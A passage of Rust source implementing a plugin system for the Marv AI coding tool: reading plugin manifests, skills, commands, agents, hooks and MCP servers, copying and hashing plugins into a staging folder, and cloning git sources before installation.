//! Plugins (#313): one installable folder that bundles skills, slash commands, agent types, lifecycle hooks and MCP
//! servers, in Claude Code's plugin layout, so its plugins install as they are.
//!
//! ```text
//! <plugin>/.claude-plugin/plugin.json   { "name", "version", "description", and optionally "skills", "commands",
//!                                          "agents" (extra paths), "hooks", "mcpServers" (a path or the object) }
//! <plugin>/skills/<name>/SKILL.md       skills, as in .marv/skills
//! <plugin>/commands/<name>.md           slash commands: loaded as skills (`/name args`)
//! <plugin>/agents/<name>.md             agent types, as in .marv/agents
//! <plugin>/hooks/hooks.json             { "hooks": { "PreToolUse": [...] } }: lifecycle hooks (crate::hooks)
//! <plugin>/.mcp.json                    { "mcpServers": { ... } }: MCP servers (marv_mcp::config)
//!
//! ~/.marv/plugins/<name>/               the installed copy (MARV_CONFIG_DIR moves it with the rest)
//! ~/.marv/plugins.json                  { "plugins": { name: { source, commit, version, enabled, hash, ... } },
//!                                         "marketplaces": { name: { source, commit, path? } } }
//! ~/.marv/marketplaces/<name>/          a marketplace's catalog (.claude-plugin/marketplace.json), cloned
//! ```
//!
//! - **Everything is shown before it's written** ([`Prepared::summary`]): the plugin is copied (or cloned) into a
//!   staging folder inside the config folder first, read from there, and that exact copy is what's installed, so
//!   nothing can change between what the person saw and what runs. Hooks and MCP servers are listed command by
//!   command: they run outside the sandbox, as the person. The TUI asks; `marv plugin add` asks in a terminal and
//!   needs `--yes` otherwise when the plugin has hooks or MCP servers ([`Prepared::runs_commands`]).
//! - **Pinned**: a git plugin is cloned once and its commit recorded; it changes only when it's added again (which
//!   shows it and asks again). `<url>#<ref>` picks a branch, tag or commit.
//! - **Same trust as the person's own config, and only through the install**: a plugin's hooks and MCP servers load
//!   only for a plugin in `plugins.json` whose files hash to what was installed ([`Entry::hash`]). A folder dropped
//!   into `plugins/` loads nothing, and an installed copy whose files changed (hooks.json, a hook's script) loads
//!   nothing until it's added again. The config folder is out of the sandbox's reach (its `plugins/` is shown
//!   read-only so skill scripts can run), so the model can't plant or change one. Projects can't add plugins.
//! - Plugin skills, commands and agent types count as personal ones (the person installed them); a personal or a
//!   project's one with the same name wins. `${CLAUDE_PLUGIN_ROOT}` (and `${MARV_PLUGIN_ROOT}`) in hooks and MCP
//!   entries is the installed folder.
//! - **Prompt cache**: everything loads at a session's start with the person's skills and agents (the system prompt
//!   lists them); an install, a removal or a switch takes effect at the next start, never mid-session.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use marv_mcp::config::{LoadedConfig, McpServerConfig, ServerSource, parse_server};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};

use crate::agents::{AgentSource, AgentType, parse_agent};
use crate::frontmatter::parse_frontmatter;
use crate::hooks::{HookEvent, Hooks};
use crate::skills::{LoadedSkill, SkillSource, cap_body, read_skill, valid_name};

/// In the config folder: what's installed, and the marketplaces added.
pub const REGISTRY_FILE: &str = "plugins.json";
/// In the config folder: one installed copy per plugin.
pub const PLUGINS_DIR: &str = "plugins";
/// In the config folder: cloned marketplace catalogs.
pub const MARKETPLACES_DIR: &str = "marketplaces";
/// A plugin's manifest, where Claude Code keeps it.
pub const MANIFEST: &str = ".claude-plugin/plugin.json";
/// A marketplace's catalog.
pub const MARKETPLACE_MANIFEST: &str = ".claude-plugin/marketplace.json";
/// What a hook command or an MCP entry names the installed folder by (Claude Code's, then Marv's).
pub const ROOT_VARS: [&str; 2] = ["CLAUDE_PLUGIN_ROOT", "MARV_PLUGIN_ROOT"];
/// A plugin may hold at most this many files…
pub const MAX_FILES: usize = 2_000;
/// …and this many bytes.
pub const MAX_BYTES: u64 = 50 * 1024 * 1024;
/// How long one git command may take (a clone over a slow link).
pub const GIT_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(300);

/// One installed plugin, as `plugins.json` records it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Entry {
    /// What it was added from, as the person typed it (a path, a git URL, or `name@marketplace`).
    pub source: String,
    /// The git commit it was installed at.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub commit: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub version: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub marketplace: Option<String>,
    #[serde(default = "yes")]
    pub enabled: bool,
    /// [`tree_hash`] of the installed copy, as the person approved it: its hooks and MCP servers load only while the
    /// copy still hashes to this.
    pub hash: String,
}

fn yes() -> bool {
    true
}

/// One added marketplace.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Marketplace {
    pub source: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub commit: Option<String>,
    /// A local folder, read where it is (a git one is cloned into [`MARKETPLACES_DIR`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<PathBuf>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Registry {
    #[serde(default)]
    pub plugins: BTreeMap<String, Entry>,
    #[serde(default)]
    pub marketplaces: BTreeMap<String, Marketplace>,
}

impl Registry {
    /// Missing, unreadable or the wrong shape: nothing installed (so nothing of a plugin runs).
    pub fn read(config_dir: &Path) -> Self {
        std::fs::read_to_string(config_dir.join(REGISTRY_FILE))
            .ok()
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or_default()
    }

    async fn write(&self, config_dir: &Path) -> Result<(), String> {
        let text = serde_json::to_string_pretty(self).map_err(|e| e.to_string())?;
        marv_fs::write_private(&config_dir.join(REGISTRY_FILE), &format!("{text}\n"))
            .await
            .map_err(|e| format!("Couldn't write {REGISTRY_FILE}: {e}"))
    }
}

pub fn plugin_dir(config_dir: &Path, name: &str) -> PathBuf {
    config_dir.join(PLUGINS_DIR).join(name)
}

// ---------------------------------------------------------------------------------------------------------------
// Reading a plugin folder.
// ---------------------------------------------------------------------------------------------------------------

/// The manifest's fields (from `plugin.json`, or a marketplace entry standing in for a plugin without one).
fn manifest(dir: &Path, fallback: Option<&Map<String, Value>>) -> Result<Map<String, Value>, String> {
    match std::fs::read_to_string(dir.join(MANIFEST)) {
        Ok(text) => match serde_json::from_str::<Value>(&text) {
            Ok(Value::Object(map)) => Ok(map),
            Ok(_) => Err(format!("{MANIFEST}: expected an object")),
            Err(e) => Err(format!("{MANIFEST}: {e}")),
        },
        Err(_) => Ok(fallback.cloned().unwrap_or_default()),
    }
}

fn text_field(map: &Map<String, Value>, key: &str) -> Option<String> {
    map.get(key).and_then(Value::as_str).map(str::trim).filter(|s| !s.is_empty()).map(str::to_string)
}

/// A path the manifest names (`./commands/x.md`), inside the plugin after realpath, or a problem.
fn inside(dir: &Path, rel: &str, problems: &mut Vec<String>) -> Option<PathBuf> {
    let rel = rel.trim_start_matches("./");
    match marv_sandbox::resolve_within(dir, rel) {
        Ok(path) => Some(path),
        Err(marv_sandbox::SandboxError::Missing(_)) => {
            problems.push(format!("{rel}: not found in the plugin."));
            None
        }
        Err(_) => {
            problems.push(format!("{rel}: leads outside the plugin, so it wasn't loaded."));
            None
        }
    }
}

/// The default folder (when it's there) and the manifest's extra paths under `key` (a string or a list).
fn component_paths(dir: &Path, map: &Map<String, Value>, key: &str, problems: &mut Vec<String>) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(path) = marv_sandbox::resolve_within(dir, key)
        && path.is_dir()
    {
        out.push(path);
    }
    let extra: Vec<&str> = match map.get(key) {
        Some(Value::String(s)) => vec![s.as_str()],
        Some(Value::Array(list)) => list.iter().filter_map(Value::as_str).collect(),
        _ => Vec::new(),
    };
    for rel in extra {
        if let Some(path) = inside(dir, rel, problems)
            && !out.contains(&path)
        {
            out.push(path);
        }
    }
    out
}

/// A JSON component (`hooks`, `mcpServers`): the manifest's object, the file it names, or the default file.
fn json_component(dir: &Path, map: &Map<String, Value>, key: &str, default: &str, problems: &mut Vec<String>) -> Option<Value> {
    let file = match map.get(key) {
        Some(Value::Object(o)) => return Some(Value::Object(o.clone())),
        Some(Value::String(rel)) => inside(dir, rel, problems)?,
        _ => marv_sandbox::resolve_within(dir, default).ok().filter(|p| p.is_file())?,
    };
    let shown = file.strip_prefix(dir).unwrap_or(&file).display().to_string();
    match std::fs::read_to_string(&file)
        .map_err(|e| e.to_string())
        .and_then(|t| serde_json::from_str(&t).map_err(|e| e.to_string()))
    {
        Ok(value) => Some(value),
        Err(e) => {
            problems.push(format!("{shown}: {e}"));
            None
        }
    }
}

/// `{ "hooks": { events } }` (hooks.json) or the events object itself.
fn hook_events(value: &Value) -> &Value {
    value.get("hooks").filter(|h| h.is_object()).unwrap_or(value)
}

/// `{ "mcpServers": { … } }` (.mcp.json) or the servers object itself, in file order.
fn mcp_entries(value: &Value) -> Vec<(String, Value)> {
    let servers = value.get("mcpServers").filter(|s| s.is_object()).unwrap_or(value);
    let Ok(ordered) = serde_json::from_value::<marv_mcp::config::OrderedEntries>(servers.clone()) else { return Vec::new() };
    ordered.0
}

/// A command file (`commands/review.md`) as a skill: `/review args` sends its text, as Claude Code does. Its
/// frontmatter is optional; the description falls back to its first line.
fn read_command(path: &Path, shown: &str) -> Result<LoadedSkill, String> {
    let text = std::fs::read_to_string(path).map_err(|e| format!("{shown}: couldn't be read ({e})."))?;
    let stem = path.file_stem().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default();
    let (fields, body) = if text.starts_with("---") {
        let parsed = parse_frontmatter(&text, shown)?;
        (parsed.fields, parsed.body)
    } else {
        (Map::new(), text.trim().to_string())
    };
    if !valid_name(&stem) {
        return Err(format!("{shown}: the name \"{stem}\" should be lowercase letters, digits and dashes."));
    }
    let description = text_field(&fields, "description").unwrap_or_else(|| {
        let first = body.lines().map(str::trim).find(|l| !l.is_empty()).unwrap_or("A plugin command");
        first.trim_start_matches('#').trim().chars().take(120).collect()
    });
    Ok(LoadedSkill {
        skill: marv_tools::Skill {
            name: stem,
            description,
            dir: path.parent().unwrap_or(path).to_path_buf(),
            body: cap_body(body, shown),
            files: Vec::new(),
            trusted_files: None,
        },
        source: SkillSource::Plugin,
        link: None,
    })
}

/// What a plugin folder holds, read once.
#[derive(Debug, Clone, Default)]
pub struct Contents {
    pub name: String,
    pub version: Option<String>,
    pub description: Option<String>,
    /// Its skills and its commands (as skills), by name.
    pub skills: Vec<LoadedSkill>,
    /// Which of `skills` are commands.
    pub commands: Vec<String>,
    pub agents: Vec<AgentType>,
    /// Its hooks, `${CLAUDE_PLUGIN_ROOT}` not yet filled in.
    pub hooks: Hooks,
    /// Its MCP servers' entries, in file order, `${VAR}`s unexpanded.
    pub mcp: Vec<(String, Value)>,
    /// What couldn't be read, and why.
    pub problems: Vec<String>,
}

impl Contents {
    fn has_hooks(&self) -> bool {
        !self.hooks.session_start.is_empty() || !self.hooks.events.is_empty()
    }
}

/// Reads the plugin in `dir`. `fallback`: a marketplace entry's fields, for a plugin without a `plugin.json`.
/// `name`: the name to use when neither gives one (the folder's).
pub fn read_plugin(dir: &Path, fallback: Option<&Map<String, Value>>, name: &str) -> Result<Contents, String> {
    let map = manifest(dir, fallback)?;
    let name = text_field(&map, "name").unwrap_or_else(|| name.to_string());
    if !valid_name(&name) {
        return Err(format!(
            "The plugin's name \"{}\" should be lowercase letters, digits and dashes.",
            marv_core::printable(&name)
        ));
    }
    let mut out = Contents {
        version: text_field(&map, "version"),
        description: text_field(&map, "description"),
        name: name.clone(),
        ..Contents::default()
    };
    let mut problems = Vec::new();
    let shown = |path: &Path| format!("plugin {name}: {}", path.strip_prefix(dir).unwrap_or(path).display());
    let mut skills: BTreeMap<String, LoadedSkill> = BTreeMap::new();
    for base in component_paths(dir, &map, "skills", &mut problems) {
        // A path straight to one skill's folder, or a folder of skill folders.
        let folders: Vec<PathBuf> = if base.join("SKILL.md").is_file() {
            vec![base.clone()]
        } else {
            let mut names: Vec<_> = std::fs::read_dir(&base).into_iter().flatten().flatten().map(|e| e.file_name()).collect();
            names.sort();
            names.into_iter().filter_map(|n| marv_sandbox::resolve_within(&base, &n.to_string_lossy()).ok()).collect()
        };
        for folder in folders.into_iter().filter(|f| f.is_dir() && f.join("SKILL.md").is_file()) {
            let skill_md = folder.join("SKILL.md");
            if marv_sandbox::resolve_within(&folder, "SKILL.md").is_err() {
                problems.push(format!("{} leads outside its folder, so it wasn't loaded.", shown(&skill_md)));
                continue;
            }
            let folder_name = folder.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
            match read_skill(&folder, &folder_name, SkillSource::Plugin, &shown(&skill_md)) {
                Ok(skill) => {
                    skills.insert(skill.skill.name.clone(), skill);
                }
                Err(p) => problems.push(p),
            }
        }
    }
    for base in component_paths(dir, &map, "commands", &mut problems) {
        let files: Vec<PathBuf> = if base.is_file() {
            vec![base]
        } else {
            let mut names: Vec<_> = std::fs::read_dir(&base).into_iter().flatten().flatten().map(|e| e.file_name()).collect();
            names.sort();
            names
                .into_iter()
                .filter(|n| n.to_string_lossy().ends_with(".md"))
                .filter_map(|n| marv_sandbox::resolve_within(&base, &n.to_string_lossy()).ok())
                .filter(|p| p.is_file())
                .collect()
        };
        for file in files {
            match read_command(&file, &shown(&file)) {
                Ok(command) if skills.contains_key(&command.skill.name) => {
                    problems.push(format!("{}: a skill of the plugin has that name, so it wasn't loaded.", shown(&file)));
                }
                Ok(command) => {
                    out.commands.push(command.skill.name.clone());
                    skills.insert(command.skill.name.clone(), command);
                }
                Err(p) => problems.push(p),
            }
        }
    }
    out.skills = skills.into_values().collect();
    let mut agents: BTreeMap<String, AgentType> = BTreeMap::new();
    for base in component_paths(dir, &map, "agents", &mut problems) {
        let files: Vec<PathBuf> = if base.is_file() {
            vec![base]
        } else {
            let mut names: Vec<_> = std::fs::read_dir(&base).into_iter().flatten().flatten().map(|e| e.file_name()).collect();
            names.sort();
            names
                .into_iter()
                .filter(|n| n.to_string_lossy().ends_with(".md"))
                .filter_map(|n| marv_sandbox::resolve_within(&base, &n.to_string_lossy()).ok())
                .filter(|p| p.is_file())
                .collect()
        };
        for file in files {
            let file_name = file.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
            let result = std::fs::read_to_string(&file)
                .map_err(|e| format!("{}: couldn't be read ({e}).", shown(&file)))
                .and_then(|text| parse_agent(&text, &file_name, AgentSource::Plugin, &shown(&file)));
            match result {
                Ok(agent) => {
                    agents.insert(agent.name.clone(), agent);
                }
                Err(p) => problems.push(p),
            }
        }
    }
    out.agents = agents.into_values().collect();
    if let Some(value) = json_component(dir, &map, "hooks", "hooks/hooks.json", &mut problems) {
        match Hooks::from_value(hook_events(&value)) {
            Ok(hooks) => out.hooks = hooks,
            Err(e) => problems.push(format!("plugin {name}: {e}")),
        }
    }
    if let Some(value) = json_component(dir, &map, "mcpServers", ".mcp.json", &mut problems) {
        for (server, raw) in mcp_entries(&value) {
            match marv_mcp::config::check_entry(&server, &raw) {
                Ok(()) => out.mcp.push((server, raw)),
                Err(e) => problems.push(format!("plugin {name}: {e}")),
            }
        }
    }
    out.problems = problems;
    Ok(out)
}

// ---------------------------------------------------------------------------------------------------------------
// Copying and hashing.
// ---------------------------------------------------------------------------------------------------------------

/// Copies `from` into `to` (made fresh): regular files and folders only, never `.git`, never through a symlink (a
/// link is left out and counted, so a plugin can't make Marv copy a file of yours). At most [`MAX_FILES`] files and
/// [`MAX_BYTES`] bytes. Keeps the executable bit (hook scripts). Returns how many links were left out.
pub fn copy_tree(from: &Path, to: &Path) -> Result<usize, String> {
    fn walk(from: &Path, to: &Path, files: &mut usize, bytes: &mut u64, links: &mut usize) -> Result<(), String> {
        std::fs::create_dir_all(to).map_err(|e| format!("Couldn't make {}: {e}", to.display()))?;
        let mut entries: Vec<_> =
            std::fs::read_dir(from).map_err(|e| format!("Couldn't read {}: {e}", from.display()))?.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            let name = entry.file_name();
            if name == ".git" {
                continue;
            }
            let Ok(kind) = entry.file_type() else { continue };
            let (src, dst) = (entry.path(), to.join(&name));
            if kind.is_symlink() {
                *links += 1;
            } else if kind.is_dir() {
                walk(&src, &dst, files, bytes, links)?;
            } else if kind.is_file() {
                *files += 1;
                *bytes += entry.metadata().map(|m| m.len()).unwrap_or(0);
                if *files > MAX_FILES || *bytes > MAX_BYTES {
                    return Err(format!(
                        "It's too big for a plugin (more than {MAX_FILES} files or {} MB).",
                        MAX_BYTES / 1024 / 1024
                    ));
                }
                std::fs::copy(&src, &dst).map_err(|e| format!("Couldn't copy {}: {e}", src.display()))?;
            }
        }
        Ok(())
    }
    let (mut files, mut bytes, mut links) = (0, 0, 0);
    walk(from, to, &mut files, &mut bytes, &mut links)?;
    Ok(links)
}

/// A hash of every file in `dir` (relative path, executable bit and contents), in a fixed order. Symlinks count by
/// their target text, so one planted later changes it.
pub fn tree_hash(dir: &Path) -> String {
    use sha2::{Digest, Sha256};
    use std::os::unix::fs::PermissionsExt;
    fn walk(root: &Path, current: &Path, hasher: &mut Sha256) {
        let Ok(entries) = std::fs::read_dir(current) else { return };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            let path = entry.path();
            let rel = path.strip_prefix(root).unwrap_or(&path).to_string_lossy().into_owned();
            let Ok(meta) = std::fs::symlink_metadata(&path) else { continue };
            if meta.file_type().is_symlink() {
                let target = std::fs::read_link(&path).map(|t| t.to_string_lossy().into_owned()).unwrap_or_default();
                hasher.update(format!("L\0{rel}\0{target}\n"));
            } else if meta.is_dir() {
                hasher.update(format!("D\0{rel}\n"));
                walk(root, &path, hasher);
            } else {
                let exec = meta.permissions().mode() & 0o111 != 0;
                let contents = std::fs::read(&path).unwrap_or_default();
                hasher.update(format!("F\0{rel}\0{exec}\0{}\0", contents.len()));
                hasher.update(&contents);
                hasher.update(b"\n");
            }
        }
    }
    let mut hasher = Sha256::new();
    walk(dir, dir, &mut hasher);
    hasher.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// A folder inside the config folder, removed when dropped unless [`Staging::keep`] took it.
#[derive(Debug)]
struct Staging(Option<PathBuf>);

impl Staging {
    fn new(config_dir: &Path, under: &str) -> Result<Self, String> {
        let dir = config_dir.join(under).join(format!(".staging-{}", marv_fs::random_hex()));
        std::fs::create_dir_all(&dir).map_err(|e| format!("Couldn't make {}: {e}", dir.display()))?;
        Ok(Self(Some(dir)))
    }

    fn path(&self) -> &Path {
        self.0.as_deref().expect("staging folder")
    }

    /// Moves it to `to` (replacing what's there) and stops it from being removed.
    fn keep(mut self, to: &Path) -> Result<(), String> {
        let from = self.0.take().expect("staging folder");
        let result = (|| {
            if std::fs::symlink_metadata(to).is_ok() {
                std::fs::remove_dir_all(to)?;
            }
            std::fs::rename(&from, to)
        })();
        if result.is_err() {
            let _ = std::fs::remove_dir_all(&from);
        }
        result.map_err(|e| format!("Couldn't put it in {}: {e}", to.display()))
    }
}

impl Drop for Staging {
    fn drop(&mut self) {
        if let Some(dir) = self.0.take() {
            let _ = std::fs::remove_dir_all(dir);
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------
// Sources and git.
// ---------------------------------------------------------------------------------------------------------------

/// Where a plugin (or a marketplace) comes from.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Source {
    /// A folder on this machine.
    Local(PathBuf),
    /// A git repository: cloned. `reference`: a branch, tag or commit (`<url>#<ref>`).
    Git { url: String, reference: Option<String> },
    /// `<plugin>@<marketplace>`.
    Market { plugin: String, marketplace: String },
}

/// What the person typed: an existing folder, a git URL (`https://…`, `ssh://…`, `git@host:…`, `file://…`, with an
/// optional `#ref`), `owner/repo` (GitHub), or `plugin@marketplace`.
pub fn parse_source(text: &str, cwd: &Path) -> Result<Source, String> {
    let text = text.trim();
    if text.is_empty() {
        return Err("Name a plugin: a folder, a git URL, owner/repo on GitHub, or <plugin>@<marketplace>.".into());
    }
    let expanded = match text.strip_prefix("~/") {
        Some(rest) => crate::paths::home_dir().join(rest),
        None => cwd.join(text),
    };
    if expanded.is_dir() {
        return Ok(Source::Local(expanded));
    }
    let (url, reference) = match text.rsplit_once('#') {
        Some((u, r)) if !r.is_empty() => (u, Some(r.to_string())),
        _ => (text, None),
    };
    if url.starts_with("http://") {
        return Err("Plain http isn't safe for code that will run: use the https:// URL.".into());
    }
    if ["https://", "ssh://", "git://", "file://"].iter().any(|p| url.starts_with(p))
        || (url.starts_with("git@") && url.contains(':'))
    {
        return Ok(Source::Git { url: url.to_string(), reference });
    }
    if let Some((plugin, marketplace)) = text.split_once('@')
        && valid_name(plugin)
        && valid_name(marketplace)
    {
        return Ok(Source::Market { plugin: plugin.into(), marketplace: marketplace.into() });
    }
    let github = |s: &str| !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c));
    if let Some((owner, repo)) = url.split_once('/')
        && github(owner)
        && github(repo)
        && !owner.starts_with('.')
    {
        return Ok(Source::Git { url: format!("https://github.com/{owner}/{repo}.git"), reference });
    }
    Err(format!("There's no folder \"{}\", and it isn't a git URL or <plugin>@<marketplace>.", marv_core::printable(text)))
}

/// Runs git with no prompts (a missing login fails instead of waiting for a person: `marv -p` never hangs), stdin
/// closed, and a time limit. Git's own stderr is the error.
async fn git(args: &[&str], cwd: Option<&Path>) -> Result<String, String> {
    let mut cmd = tokio::process::Command::new("git");
    cmd.args(args).stdin(std::process::Stdio::null()).kill_on_drop(true).env("GIT_TERMINAL_PROMPT", "0");
    if std::env::var_os("GIT_SSH_COMMAND").is_none() {
        cmd.env("GIT_SSH_COMMAND", "ssh -o BatchMode=yes");
    }
    if let Some(cwd) = cwd {
        cmd.current_dir(cwd);
    }
    let out = match tokio::time::timeout(GIT_TIMEOUT, cmd.output()).await {
        Ok(Ok(out)) => out,
        Ok(Err(e)) => return Err(format!("couldn't run git: {e}")),
        Err(_) => return Err(format!("git took longer than {} s", GIT_TIMEOUT.as_secs())),
    };
    if out.status.success() {
        Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
    } else {
        let err = String::from_utf8_lossy(&out.stderr);
        Err(marv_core::printable(err.trim().lines().last().unwrap_or("git failed")))
    }
}

fn looks_like_commit(reference: &str) -> bool {
    reference.len() >= 7 && reference.len() <= 40 && reference.chars().all(|c| c.is_ascii_hexdigit())
}

/// Clones `url` (at `reference`) into `dest`, and returns the commit it's at. A branch or tag is a shallow clone; a
/// commit needs the history to find it.
async fn clone(url: &str, reference: Option<&str>, dest: &Path) -> Result<String, String> {
    let dest_text = dest.to_string_lossy().into_owned();
    match reference {
        Some(commit) if looks_like_commit(commit) => {
            git(&["clone", "--quiet", "--no-checkout", "--", url, &dest_text], None).await?;
            git(&["checkout", "--quiet", "--detach", commit], Some(dest)).await?;
        }
        Some(branch) => {
            git(&["clone", "--quiet", "--depth", "1", "--branch", branch, "--", url, &dest_text], None).await.map(drop)?
        }
        None => git(&["clone", "--quiet", "--depth", "1", "--", url, &dest_text], None).await.map(drop)?,
    }
    git(&["rev-parse", "HEAD"], Some(dest)).await
}

/// A marketplace entry's `source`: a path in the marketplace, or a git repository.
fn market_source(entry: &Map<String, Value>, root: &Path, plugin_root: Option<&str>) -> Result<Source, String> {
    match entry.get("source") {
        Some(Value::String(rel)) => {
            let rel = rel.trim_start_matches("./");
            let rel = match plugin_root {
                Some(base) if !rel.is_empty() => format!("{}/{rel}", base.trim_start_matches("./").trim_end_matches('/')),
                _ => rel.to_string(),
            };
            let dir = marv_sandbox::resolve_within(root, &rel)
                .map_err(|_| format!("Its source \"{}\" isn't a folder in the marketplace.", marv_core::printable(&rel)))?;
            Ok(Source::Local(dir))
        }
        Some(Value::Object(o)) => {
            let reference = text_field(o, "sha").or_else(|| text_field(o, "ref"));
            match o.get("source").and_then(Value::as_str) {
                Some("github") => {
                    let repo = text_field(o, "repo").ok_or("Its github source names no repo.")?;
                    Ok(Source::Git { url: format!("https://github.com/{repo}.git"), reference })
                }
                Some("url" | "git") => {
                    let url = text_field(o, "url").ok_or("Its source names no url.")?;
                    match parse_source(&url, root)? {
                        Source::Git { url, reference: r } => Ok(Source::Git { url, reference: reference.or(r) }),
                        _ => Err("Its source url isn't a git URL.".into()),
                    }
                }
                other => Err(format!("Its source type {other:?} isn't supported (a path, github or url).")),
            }
        }
        _ => Err("It names no source.".into()),
    }
}

/// A marketplace's catalog: its name and its plugin entries.
fn read_catalog(dir: &Path) -> Result<(String, Map<String, Value>), String> {
    let text = std::fs::read_to_string(dir.join(MARKETPLACE_MANIFEST))
        .map_err(|_| format!("There's no {MARKETPLACE_MANIFEST} there, so it isn't a plugin marketplace."))?;
    match serde_json::from_str::<Value>(&text) {
        Ok(Value::Object(map)) => {
            let name = text_field(&map, "name").ok_or(format!("{MARKETPLACE_MANIFEST} names no marketplace."))?;
            if !valid_name(&name) {
                return Err(format!(
                    "The marketplace's name \"{}\" should be lowercase letters, digits and dashes.",
                    marv_core::printable(&name)
                ));
            }
            Ok((name, map))
        }
        Ok(_) => Err(format!("{MARKETPLACE_MANIFEST}: expected an object")),
        Err(e) => Err(format!("{MARKETPLACE_MANIFEST}: {e}")),
    }
}

fn catalog_entries(catalog: &Map<String, Value>) -> Vec<&Map<String, Value>> {
    catalog.get("plugins").and_then(Value::as_array).map(|l| l.iter().filter_map(Value::as_object).collect()).unwrap_or_default()
}

fn marketplace_root(config_dir: &Path, name: &str, m: &Marketplace) -> PathBuf {
    m.path.clone().unwrap_or_else(|| config_dir.join(MARKETPLACES_DIR).join(name))
}

// ---------------------------------------------------------------------------------------------------------------
// Installing.
// ---------------------------------------------------------------------------------------------------------------

/// A plugin copied into a staging folder and read from there, ready to show and install.
#[derive(Debug)]
pub struct Prepared {
    pub contents: Contents,
    pub entry: Entry,
    /// What's installed now under that name, if anything.
    pub replaces: Option<Entry>,
    /// Symlinks left out of the copy.
    pub links_skipped: usize,
    staging: Staging,
}

/// Copies or clones the plugin `text` names into a staging folder in `config_dir` and reads it. `say` hears what's
/// fetched over the network before it is.
pub async fn prepare(
    config_dir: &Path,
    text: &str,
    cwd: &Path,
    say: &(dyn Fn(String) + Send + Sync),
) -> Result<Prepared, String> {
    let registry = Registry::read(config_dir);
    let source = parse_source(text, cwd)?;
    let staging = Staging::new(config_dir, PLUGINS_DIR)?;
    let copy = staging.path().to_path_buf();
    let mut fallback = None;
    let mut marketplace = None;
    // A git source is cloned into a folder of its own, then copied like a local one (no .git, no symlinks).
    let fetch = async |url: &str, reference: Option<&str>, what: String| -> Result<(String, usize), String> {
        let at = reference.map(|r| format!(" at {r}")).unwrap_or_default();
        say(format!("Fetching {what}{}{at} with git (network)…", marv_core::printable(url)));
        let cloned = Staging::new(config_dir, PLUGINS_DIR)?;
        let commit = clone(url, reference, cloned.path()).await.map_err(|e| format!("Couldn't fetch it: {e}"))?;
        Ok((commit, copy_tree(cloned.path(), &copy)?))
    };
    let (commit, links, folder_name) = match &source {
        Source::Local(dir) => (None, copy_tree(dir, &copy)?, dir.file_name().map(|n| n.to_string_lossy().into_owned())),
        Source::Git { url, reference } => {
            let (commit, links) = fetch(url, reference.as_deref(), String::new()).await?;
            let name = url.trim_end_matches('/').trim_end_matches(".git").rsplit(['/', ':']).next().map(str::to_string);
            (Some(commit), links, name)
        }
        Source::Market { plugin, marketplace: market } => {
            let m = registry.marketplaces.get(market).ok_or_else(|| {
                format!(
                    "There's no marketplace called \"{market}\": add it with `marv plugin marketplace add <git url or folder>`."
                )
            })?;
            let root = marketplace_root(config_dir, market, m);
            let (_, catalog) = read_catalog(&root)?;
            let entry = catalog_entries(&catalog)
                .into_iter()
                .find(|e| text_field(e, "name").as_deref() == Some(plugin.as_str()))
                .ok_or_else(|| format!("The {market} marketplace has no plugin called \"{plugin}\"."))?;
            let plugin_root = catalog.get("metadata").and_then(|m| m.get("pluginRoot")).and_then(Value::as_str);
            let resolved = market_source(entry, &root, plugin_root).map_err(|e| format!("{plugin}@{market}: {e}"))?;
            fallback = Some(entry.clone());
            marketplace = Some(market.clone());
            match resolved {
                Source::Local(dir) => (m.commit.clone(), copy_tree(&dir, &copy)?, Some(plugin.clone())),
                Source::Git { url, reference } => {
                    let (commit, links) = fetch(&url, reference.as_deref(), format!("{plugin} from ")).await?;
                    (Some(commit), links, Some(plugin.clone()))
                }
                Source::Market { .. } => unreachable!("a marketplace entry's source is a path or git"),
            }
        }
    };
    let contents = read_plugin(&copy, fallback.as_ref(), folder_name.as_deref().unwrap_or("plugin"))?;
    if contents.skills.is_empty() && contents.agents.is_empty() && !contents.has_hooks() && contents.mcp.is_empty() {
        let why = contents.problems.first().map(|p| format!(" ({})", marv_core::printable(p))).unwrap_or_default();
        return Err(format!("{} has no skills, commands, agents, hooks or MCP servers Marv can use{why}.", contents.name));
    }
    let entry = Entry {
        source: text.trim().to_string(),
        commit,
        version: contents.version.clone(),
        marketplace,
        enabled: true,
        hash: tree_hash(&copy),
    };
    let replaces = registry.plugins.get(&contents.name).cloned();
    Ok(Prepared { contents, entry, replaces, links_skipped: links, staging })
}

fn short(commit: &str) -> &str {
    &commit[..commit.len().min(12)]
}

fn version_text(entry: &Entry) -> String {
    let mut parts = Vec::new();
    if let Some(v) = &entry.version {
        parts.push(marv_core::printable(v));
    }
    if let Some(c) = &entry.commit {
        parts.push(format!("commit {}", short(c)));
    }
    parts.join(", ")
}

impl Prepared {
    pub fn name(&self) -> &str {
        &self.contents.name
    }

    /// Whether installing it would run commands of its own: hooks or MCP servers. These need an explicit yes.
    pub fn runs_commands(&self) -> bool {
        self.contents.has_hooks() || !self.contents.mcp.is_empty()
    }

    /// What installing it adds, all of it, for the person to read before saying yes.
    pub fn summary(&self) -> String {
        let p = marv_core::printable;
        let c = &self.contents;
        let mut lines = Vec::new();
        let version = version_text(&self.entry);
